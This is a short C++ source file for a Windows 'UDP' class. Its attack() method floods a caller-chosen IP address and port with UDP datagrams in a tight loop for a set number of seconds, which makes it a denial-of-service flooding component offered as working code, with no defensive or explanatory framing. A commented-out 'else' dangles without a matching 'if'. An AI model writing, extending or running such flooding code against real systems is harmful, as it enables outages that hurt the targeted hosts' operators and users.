#include "UDP.h"
#include <iostream>
#include <chrono>
#include <thread>
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

UDP::UDP(const std::string& target, int port, int duration)  : target(target), port(port), duration(duration) {
    // Additional initialization if necessary
}

void UDP::attack() {
    auto start_time = std::chrono::steady_clock::now();
    while (true) {
        auto current_time = std::chrono::steady_clock::now();
        auto elapsed_time = std::chrono::duration_cast<std::chrono::seconds>(current_time - start_time).count();
        if (elapsed_time >= duration) {
            break;
        }

        SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        if (sock == INVALID_SOCKET) {
            continue;
        }

        struct sockaddr_in server_addr;
        server_addr.sin_family = AF_INET;
        server_addr.sin_port = htons(port);
        inet_pton(AF_INET, target.c_str(), &server_addr.sin_addr);

        // Send the UDP packet
        int sendResult = sendto(sock, message, messageSize, 0, (struct sockaddr*)&server_addr, sizeof(server_addr));
        /*else {
            std::cout << "Sent " << sendResult << " bytes via UDP" << std::endl;
        }*/

        closesocket(sock);
    }
}
